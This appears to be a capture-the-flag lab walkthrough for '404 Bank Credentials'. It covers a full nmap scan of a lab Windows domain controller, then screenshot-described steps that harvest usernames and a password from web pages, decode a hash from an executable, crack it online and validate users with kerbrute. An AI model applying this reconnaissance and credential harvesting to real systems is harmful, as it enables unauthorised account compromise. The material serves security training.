---
title: 404 Bank Credentials Walkthrough
description: "404 Bank Credentials lab walkthrough:"
date: 2026-12-31 03:46:00 +0000
categories: [HackSmarter]
tags: [Web Enumeration, ]
media_subpath: /assets/img/404_Bank-walkthrough/
render_with_liquid: false
---

## Enumeration
### Nmap Output

```
# Nmap 7.99 scan initiated Wed Dec 30 14:29:42 2026 as: /usr/lib/nmap/nmap -vvv -p 53,80,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389,49667,49669,49670,49672,49682,49703,49722,49730,49830 -sV -v -A -Pn -oN nmap.txt 10.1.141.150
Nmap scan report for 10.1.141.150
Host is up, received user-set (0.23s latency).
Scanned at 2026-12-30 14:29:43 UTC for 124s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-title: 404 Finance Group
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-30 14:29:52Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: 404finance.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-404.404finance.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-404.404finance.local
| Issuer: commonName=404finance-DC-404-CA/domainComponent=404finance
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-30T14:12:11
| Not valid after:  2027-12-30T14:12:11
| MD5:     33fd 199a 2537 cdc0 e2c4 986c 348d 72c6
| SHA-1:   96a6 c6f5 8fe8 5659 60ab a1fe 625b 9413 3405 2639
| SHA-256: bf48 66e4 df4d 34b8 9377 a78a 64e9 f1ea a405 cc6d 6d2e f3a0 ed00 145a 5b75 c9ec
| -----BEGIN CERTIFICATE-----
| MIIGXTCCBUWgAwIBAgITFAAAAASp87BudIi/AQAAAAAABDANBgkqhkiG9w0BAQsF
| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGjAYBgoJkiaJk/IsZAEZFgo0MDRm
| aW5hbmNlMR0wGwYDVQQDExQ0MDRmaW5hbmNlLURDLTQwNC1DQTAeFw0yNjEyMzAx
| NDEyMTFaFw0yNzEyMzAxNDEyMTFaMCIxIDAeBgNVBAMTF0RDLTQwNC40MDRmaW5h
| bmNlLmxvY2FsMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA3yZAD6uV
| rYebtWj78CVQoJRybukTCRvgnOdcrw27BxtcQJtkv84Siolf490QcqjNicO1Kvq7
| nYOiA3lbKP/taCQi/ECiSmcExUUwLbOa3WHMUSY6vZMz0efll1EBZ+hVrCssWCQc
| CMuMQs+Fy7fClQmh20zrZZJlLdxjhqOR5IO0UM1DOmQe77wrAf4TS+d44kQc7Fwb
| L0Y3hJZIKT4CbsW16EJlyKLD+iDJ/kWZy/3aGEP20sFrQTD7C5WNhw2H/qkh1SWp
| fnr3lAA7js/JjtfO+S17RaXpFXxc4qwESzc0jJnWBiVRPqQATZI5h4A0ine+Gz0S
| 7Ep/leqHVM/fnQIDAQABo4IDWjCCA1YwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBh
| AGkAbgBDAG8AbgB0AHIAbwBsAGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggr
| BgEFBQcDATAOBgNVHQ8BAf8EBAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG
| 9w0DAgICAIAwDgYIKoZIhvcNAwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQME
| AS0wCwYJYIZIAWUDBAECMAsGCWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0D
| BzAdBgNVHQ4EFgQUSSksWIxhGLW7lS5N+xRyWvXeBKcwHwYDVR0jBBgwFoAUYCDD
| p0zNzj1hn627bWVopybiQqQwgdYGA1UdHwSBzjCByzCByKCBxaCBwoaBv2xkYXA6
| Ly8vQ049NDA0ZmluYW5jZS1EQy00MDQtQ0EsQ049REMtNDA0LENOPUNEUCxDTj1Q
| dWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0
| aW9uLERDPTQwNGZpbmFuY2UsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9u
| TGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggr
| BgEFBQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPTQwNGZpbmFu
| Y2UtREMtNDA0LUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxD
| Tj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPTQwNGZpbmFuY2UsREM9bG9j
| YWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25B
| dXRob3JpdHkwQwYDVR0RBDwwOqAfBgkrBgEEAYI3GQGgEgQQrWGYGlXpVEOwHBNc
| wFZNIYIXREMtNDA0LjQwNGZpbmFuY2UubG9jYWwwTgYJKwYBBAGCNxkCBEEwP6A9
| BgorBgEEAYI3GQIBoC8ELVMtMS01LTIxLTI5NTY3MjU0NzMtMzE3NzgyOTE4LTI3
| OTU2MzY0OTYtMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEACofs5nUFUf7fxExc2pQE
| AOrwSlIUWpER9gICtuLFWlb1NZEOvnCvwGQ+gzDZIwnBHmv5rNyAwY+EFEIlCgB2
| POFzXPYyOHs9c/rmS1+ePndn6Tnk7x3+175nPI0v0dRizDzO8FOknyvpU1AxEiGZ
| h/T3CEJhOXwAzMnEAFSVHupcZbTHYMElq9Jqx9HnvCp8IVvI812P3Gf5KPvugzFV
| lM0nRWgMI3LqLGX24XE0dhaZypRr8FUKvspGTRY6BwP0kL3Cmep68xcIkDWh9LOm
| A1z22ztLaSvF0wsO15p0DIr6CJJziRRfLfDjSpanc1s3ydlJrmNZBn39wt/WwSgq
| 2w==
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-30T14:31:44+00:00; 0s from scanner time.
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: 404finance.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-30T14:31:43+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC-404.404finance.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-404.404finance.local
| Issuer: commonName=404finance-DC-404-CA/domainComponent=404finance
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-30T14:12:11
| Not valid after:  2027-12-30T14:12:11
| MD5:     33fd 199a 2537 cdc0 e2c4 986c 348d 72c6
| SHA-1:   96a6 c6f5 8fe8 5659 60ab a1fe 625b 9413 3405 2639
| SHA-256: bf48 66e4 df4d 34b8 9377 a78a 64e9 f1ea a405 cc6d 6d2e f3a0 ed00 145a 5b75 c9ec
| -----BEGIN CERTIFICATE-----
| MIIGXTCCBUWgAwIBAgITFAAAAASp87BudIi/AQAAAAAABDANBgkqhkiG9w0BAQsF
| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGjAYBgoJkiaJk/IsZAEZFgo0MDRm
| aW5hbmNlMR0wGwYDVQQDExQ0MDRmaW5hbmNlLURDLTQwNC1DQTAeFw0yNjEyMzAx
| NDEyMTFaFw0yNzEyMzAxNDEyMTFaMCIxIDAeBgNVBAMTF0RDLTQwNC40MDRmaW5h
| bmNlLmxvY2FsMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA3yZAD6uV
| rYebtWj78CVQoJRybukTCRvgnOdcrw27BxtcQJtkv84Siolf490QcqjNicO1Kvq7
| nYOiA3lbKP/taCQi/ECiSmcExUUwLbOa3WHMUSY6vZMz0efll1EBZ+hVrCssWCQc
| CMuMQs+Fy7fClQmh20zrZZJlLdxjhqOR5IO0UM1DOmQe77wrAf4TS+d44kQc7Fwb
| L0Y3hJZIKT4CbsW16EJlyKLD+iDJ/kWZy/3aGEP20sFrQTD7C5WNhw2H/qkh1SWp
| fnr3lAA7js/JjtfO+S17RaXpFXxc4qwESzc0jJnWBiVRPqQATZI5h4A0ine+Gz0S
| 7Ep/leqHVM/fnQIDAQABo4IDWjCCA1YwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBh
| AGkAbgBDAG8AbgB0AHIAbwBsAGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggr
| BgEFBQcDATAOBgNVHQ8BAf8EBAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG
| 9w0DAgICAIAwDgYIKoZIhvcNAwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQME
| AS0wCwYJYIZIAWUDBAECMAsGCWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0D
| BzAdBgNVHQ4EFgQUSSksWIxhGLW7lS5N+xRyWvXeBKcwHwYDVR0jBBgwFoAUYCDD
| p0zNzj1hn627bWVopybiQqQwgdYGA1UdHwSBzjCByzCByKCBxaCBwoaBv2xkYXA6
| Ly8vQ049NDA0ZmluYW5jZS1EQy00MDQtQ0EsQ049REMtNDA0LENOPUNEUCxDTj1Q
| dWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0
| aW9uLERDPTQwNGZpbmFuY2UsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9u
| TGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggr
| BgEFBQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPTQwNGZpbmFu
| Y2UtREMtNDA0LUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxD
| Tj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPTQwNGZpbmFuY2UsREM9bG9j
| YWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25B
| dXRob3JpdHkwQwYDVR0RBDwwOqAfBgkrBgEEAYI3GQGgEgQQrWGYGlXpVEOwHBNc
| wFZNIYIXREMtNDA0LjQwNGZpbmFuY2UubG9jYWwwTgYJKwYBBAGCNxkCBEEwP6A9
| BgorBgEEAYI3GQIBoC8ELVMtMS01LTIxLTI5NTY3MjU0NzMtMzE3NzgyOTE4LTI3
| OTU2MzY0OTYtMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEACofs5nUFUf7fxExc2pQE
| AOrwSlIUWpER9gICtuLFWlb1NZEOvnCvwGQ+gzDZIwnBHmv5rNyAwY+EFEIlCgB2
| POFzXPYyOHs9c/rmS1+ePndn6Tnk7x3+175nPI0v0dRizDzO8FOknyvpU1AxEiGZ
| h/T3CEJhOXwAzMnEAFSVHupcZbTHYMElq9Jqx9HnvCp8IVvI812P3Gf5KPvugzFV
| lM0nRWgMI3LqLGX24XE0dhaZypRr8FUKvspGTRY6BwP0kL3Cmep68xcIkDWh9LOm
| A1z22ztLaSvF0wsO15p0DIr6CJJziRRfLfDjSpanc1s3ydlJrmNZBn39wt/WwSgq
| 2w==
|_-----END CERTIFICATE-----
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: 404finance.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-404.404finance.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-404.404finance.local
| Issuer: commonName=404finance-DC-404-CA/domainComponent=404finance
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-30T14:12:11
| Not valid after:  2027-12-30T14:12:11
| MD5:     33fd 199a 2537 cdc0 e2c4 986c 348d 72c6
| SHA-1:   96a6 c6f5 8fe8 5659 60ab a1fe 625b 9413 3405 2639
| SHA-256: bf48 66e4 df4d 34b8 9377 a78a 64e9 f1ea a405 cc6d 6d2e f3a0 ed00 145a 5b75 c9ec
| -----BEGIN CERTIFICATE-----
| MIIGXTCCBUWgAwIBAgITFAAAAASp87BudIi/AQAAAAAABDANBgkqhkiG9w0BAQsF
| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGjAYBgoJkiaJk/IsZAEZFgo0MDRm
| aW5hbmNlMR0wGwYDVQQDExQ0MDRmaW5hbmNlLURDLTQwNC1DQTAeFw0yNjEyMzAx
| NDEyMTFaFw0yNzEyMzAxNDEyMTFaMCIxIDAeBgNVBAMTF0RDLTQwNC40MDRmaW5h
| bmNlLmxvY2FsMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA3yZAD6uV
| rYebtWj78CVQoJRybukTCRvgnOdcrw27BxtcQJtkv84Siolf490QcqjNicO1Kvq7
| nYOiA3lbKP/taCQi/ECiSmcExUUwLbOa3WHMUSY6vZMz0efll1EBZ+hVrCssWCQc
| CMuMQs+Fy7fClQmh20zrZZJlLdxjhqOR5IO0UM1DOmQe77wrAf4TS+d44kQc7Fwb
| L0Y3hJZIKT4CbsW16EJlyKLD+iDJ/kWZy/3aGEP20sFrQTD7C5WNhw2H/qkh1SWp
| fnr3lAA7js/JjtfO+S17RaXpFXxc4qwESzc0jJnWBiVRPqQATZI5h4A0ine+Gz0S
| 7Ep/leqHVM/fnQIDAQABo4IDWjCCA1YwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBh
| AGkAbgBDAG8AbgB0AHIAbwBsAGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggr
| BgEFBQcDATAOBgNVHQ8BAf8EBAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG
| 9w0DAgICAIAwDgYIKoZIhvcNAwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQME
| AS0wCwYJYIZIAWUDBAECMAsGCWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0D
| BzAdBgNVHQ4EFgQUSSksWIxhGLW7lS5N+xRyWvXeBKcwHwYDVR0jBBgwFoAUYCDD
| p0zNzj1hn627bWVopybiQqQwgdYGA1UdHwSBzjCByzCByKCBxaCBwoaBv2xkYXA6
| Ly8vQ049NDA0ZmluYW5jZS1EQy00MDQtQ0EsQ049REMtNDA0LENOPUNEUCxDTj1Q
| dWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0
| aW9uLERDPTQwNGZpbmFuY2UsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9u
| TGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggr
| BgEFBQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPTQwNGZpbmFu
| Y2UtREMtNDA0LUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxD
| Tj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPTQwNGZpbmFuY2UsREM9bG9j
| YWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25B
| dXRob3JpdHkwQwYDVR0RBDwwOqAfBgkrBgEEAYI3GQGgEgQQrWGYGlXpVEOwHBNc
| wFZNIYIXREMtNDA0LjQwNGZpbmFuY2UubG9jYWwwTgYJKwYBBAGCNxkCBEEwP6A9
| BgorBgEEAYI3GQIBoC8ELVMtMS01LTIxLTI5NTY3MjU0NzMtMzE3NzgyOTE4LTI3
| OTU2MzY0OTYtMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEACofs5nUFUf7fxExc2pQE
| AOrwSlIUWpER9gICtuLFWlb1NZEOvnCvwGQ+gzDZIwnBHmv5rNyAwY+EFEIlCgB2
| POFzXPYyOHs9c/rmS1+ePndn6Tnk7x3+175nPI0v0dRizDzO8FOknyvpU1AxEiGZ
| h/T3CEJhOXwAzMnEAFSVHupcZbTHYMElq9Jqx9HnvCp8IVvI812P3Gf5KPvugzFV
| lM0nRWgMI3LqLGX24XE0dhaZypRr8FUKvspGTRY6BwP0kL3Cmep68xcIkDWh9LOm
| A1z22ztLaSvF0wsO15p0DIr6CJJziRRfLfDjSpanc1s3ydlJrmNZBn39wt/WwSgq
| 2w==
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-30T14:31:44+00:00; 0s from scanner time.
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: 404finance.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-30T14:31:43+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC-404.404finance.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC-404.404finance.local
| Issuer: commonName=404finance-DC-404-CA/domainComponent=404finance
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-30T14:12:11
| Not valid after:  2027-12-30T14:12:11
| MD5:     33fd 199a 2537 cdc0 e2c4 986c 348d 72c6
| SHA-1:   96a6 c6f5 8fe8 5659 60ab a1fe 625b 9413 3405 2639
| SHA-256: bf48 66e4 df4d 34b8 9377 a78a 64e9 f1ea a405 cc6d 6d2e f3a0 ed00 145a 5b75 c9ec
| -----BEGIN CERTIFICATE-----
| MIIGXTCCBUWgAwIBAgITFAAAAASp87BudIi/AQAAAAAABDANBgkqhkiG9w0BAQsF
| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGjAYBgoJkiaJk/IsZAEZFgo0MDRm
| aW5hbmNlMR0wGwYDVQQDExQ0MDRmaW5hbmNlLURDLTQwNC1DQTAeFw0yNjEyMzAx
| NDEyMTFaFw0yNzEyMzAxNDEyMTFaMCIxIDAeBgNVBAMTF0RDLTQwNC40MDRmaW5h
| bmNlLmxvY2FsMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA3yZAD6uV
| rYebtWj78CVQoJRybukTCRvgnOdcrw27BxtcQJtkv84Siolf490QcqjNicO1Kvq7
| nYOiA3lbKP/taCQi/ECiSmcExUUwLbOa3WHMUSY6vZMz0efll1EBZ+hVrCssWCQc
| CMuMQs+Fy7fClQmh20zrZZJlLdxjhqOR5IO0UM1DOmQe77wrAf4TS+d44kQc7Fwb
| L0Y3hJZIKT4CbsW16EJlyKLD+iDJ/kWZy/3aGEP20sFrQTD7C5WNhw2H/qkh1SWp
| fnr3lAA7js/JjtfO+S17RaXpFXxc4qwESzc0jJnWBiVRPqQATZI5h4A0ine+Gz0S
| 7Ep/leqHVM/fnQIDAQABo4IDWjCCA1YwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBh
| AGkAbgBDAG8AbgB0AHIAbwBsAGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggr
| BgEFBQcDATAOBgNVHQ8BAf8EBAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG
| 9w0DAgICAIAwDgYIKoZIhvcNAwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQME
| AS0wCwYJYIZIAWUDBAECMAsGCWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0D
| BzAdBgNVHQ4EFgQUSSksWIxhGLW7lS5N+xRyWvXeBKcwHwYDVR0jBBgwFoAUYCDD
| p0zNzj1hn627bWVopybiQqQwgdYGA1UdHwSBzjCByzCByKCBxaCBwoaBv2xkYXA6
| Ly8vQ049NDA0ZmluYW5jZS1EQy00MDQtQ0EsQ049REMtNDA0LENOPUNEUCxDTj1Q
| dWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0
| aW9uLERDPTQwNGZpbmFuY2UsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9u
| TGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggr
| BgEFBQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPTQwNGZpbmFu
| Y2UtREMtNDA0LUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxD
| Tj1TZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPTQwNGZpbmFuY2UsREM9bG9j
| YWw/Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25B
| dXRob3JpdHkwQwYDVR0RBDwwOqAfBgkrBgEEAYI3GQGgEgQQrWGYGlXpVEOwHBNc
| wFZNIYIXREMtNDA0LjQwNGZpbmFuY2UubG9jYWwwTgYJKwYBBAGCNxkCBEEwP6A9
| BgorBgEEAYI3GQIBoC8ELVMtMS01LTIxLTI5NTY3MjU0NzMtMzE3NzgyOTE4LTI3
| OTU2MzY0OTYtMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEACofs5nUFUf7fxExc2pQE
| AOrwSlIUWpER9gICtuLFWlb1NZEOvnCvwGQ+gzDZIwnBHmv5rNyAwY+EFEIlCgB2
| POFzXPYyOHs9c/rmS1+ePndn6Tnk7x3+175nPI0v0dRizDzO8FOknyvpU1AxEiGZ
| h/T3CEJhOXwAzMnEAFSVHupcZbTHYMElq9Jqx9HnvCp8IVvI812P3Gf5KPvugzFV
| lM0nRWgMI3LqLGX24XE0dhaZypRr8FUKvspGTRY6BwP0kL3Cmep68xcIkDWh9LOm
| A1z22ztLaSvF0wsO15p0DIr6CJJziRRfLfDjSpanc1s3ydlJrmNZBn39wt/WwSgq
| 2w==
|_-----END CERTIFICATE-----
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC-404.404finance.local
| Issuer: commonName=DC-404.404finance.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-29T14:21:28
| Not valid after:  2027-06-30T14:21:28
| MD5:     61f7 4551 d1da 4c13 f1d0 adc3 610f 5d82
| SHA-1:   5da1 1ccd 0933 ee6d 297e ea0e f958 1b43 b26b 8b2e
| SHA-256: c9df e395 1a35 0bc8 b7d0 4fc6 0d56 7661 f5fd 22e1 cfd1 fbc7 13dc f8e8 db46 9e70
| -----BEGIN CERTIFICATE-----
| MIIC8jCCAdqgAwIBAgIQSFzEzzwMSohCNOT7KQZF5jANBgkqhkiG9w0BAQsFADAi
| MSAwHgYDVQQDExdEQy00MDQuNDA0ZmluYW5jZS5sb2NhbDAeFw0yNjEyMjkxNDIx
| MjhaFw0yNzA2MzAxNDIxMjhaMCIxIDAeBgNVBAMTF0RDLTQwNC40MDRmaW5hbmNl
| LmxvY2FsMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAxPfW/wDnKuIh
| 1k5jiQDDL+7JTEmsDsN6riyuCpkit4coLpXMLyk4DejwmfVUUVbyau4fYyLcfpSN
| Wtxw0BoaufakykAgEe8JY6sLYuGiaOTK7UI+uxp9uyQgY7ZW7o2AKGZYB7o9ALJe
| jpzy9KiTgOa10gd12t0ZRA9W08zrig29UObdKck4pcO8XQCgF3f8wm5/ggjgOl1j
| XZJngtl+5FtMWLs0VSckcBr9YUqB7HuKBzrAXWG0PIM1qByz6Mz+VyFY1IwVT/TH
| hZIRWsg9EqrnyeXyGeihrbeiDh2MdKm/ohpkaqd263oqy5h3dbKuF+PEIxp74E7n
| PVcu1J2HIQIDAQABoyQwIjATBgNVHSUEDDAKBggrBgEFBQcDATALBgNVHQ8EBAMC
| BDAwDQYJKoZIhvcNAQELBQADggEBAEEqEMw9ezEJE3TCOUVMtdsKOtaPLgV2MQBj
| mw+IZQf7EFvp6gLXS2NgCFrTLSX76i9zJa0FIiGnKDfu8bnPstLT6uRINnHmlbph
| qVmUZHVrUPuUeuQGfWRL3ptlPyaiyaWKfAZr663WGaPqZc6ycdm66Cql1CyHI5Yk
| wce1tGq5e5X4hMfzACSCJE6RahWkJQCG7N5LbIPHIaNZp/fQIxQPFXDxDN4u3ITn
| Z8fItMaVhDrVRobiaMvENloDDjegQNMM66yT08wX+13ZiqQ4jfc/kDdKGMBsOfnJ
| J73M8R183RS3GheaBqUaEYIKH+XYOF0lS8vClHVl5mvbA361zS0=
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-30T14:31:43+00:00; 0s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: FINANCE404
|   NetBIOS_Domain_Name: FINANCE404
|   NetBIOS_Computer_Name: DC-404
|   DNS_Domain_Name: 404finance.local
|   DNS_Computer_Name: DC-404.404finance.local
|   Product_Version: 10.0.17763
|_  System_Time: 2026-12-30T14:31:04+00:00
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49670/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49672/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49682/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49703/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49722/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49730/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49830/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2019|10 (92%)
OS CPE: cpe:/o:microsoft:windows_server_2019 cpe:/o:microsoft:windows_10
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Microsoft Windows Server 2019 (92%), Microsoft Windows 10 1903 - 22H2 (85%), Microsoft Windows 10 1607 (85%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=12/30%OT=53%CT=%CU=%PV=Y%DS=3%DC=T%G=N%TM=6B3515D3%P=x86_64-pc-linux-gnu)
SEQ(SP=100%GCD=5%ISR=109%TI=I%TS=U)
SEQ(SP=105%GCD=1%ISR=10E%TI=I%TS=U)
OPS(O1=M510NW8NNS%O2=M510NW8NNS%O3=M510NW8%O4=M510NW8NNS%O5=M510NW8NNS%O6=M510NNS)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FF70)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=261 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: DC-404; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 0s, deviation: 0s, median: 0s
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 27702/tcp): CLEAN (Timeout)
|   Check 2 (port 33605/tcp): CLEAN (Timeout)
|   Check 3 (port 22824/udp): CLEAN (Timeout)
|   Check 4 (port 39445/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-time: 
|   date: 2026-12-30T14:31:03
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

TRACEROUTE (using port 445/tcp)
HOP RTT       ADDRESS
1   229.62 ms 10.200.0.1
2   ...
3   230.51 ms 10.1.141.150

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Dec 30 14:31:47 2026 -- 1 IP address (1 host up) scanned in 125.95 seconds
```

### HTTP Enumeration

Homepage

![alt text](image.png)

History page

![alt text](image-1.png)

Services Page

![alt text](image-2.png)

Found some users details on the homepage.

![alt text](image-5.png)

![alt text](image-6.png)

Found a password on history page, storing it in `pass.txt` file.

![alt text](image-3.png)

Found a .exe file on service page.

![alt text](image-4.png)

We will try to strings the .exe file to find something suspicious. And luckily we found a base64 encoded data.

![alt text](image-10.png)

We will now decrypt the base64 enoded data, which turns out to be a `MD5` hash.

![alt text](image-9.png)

Now we will go to ![hash-decrypt](https://hashes.com/en/decrypt/hash), to decrypt the hash. And viola we got the password and we have stored it in `pass.txt` file.

![alt text](image-8.png)

### SMB Enumeration

Running kerbrute to check if the users are correct or not.

All users are valid

![alt text](image-7.png)

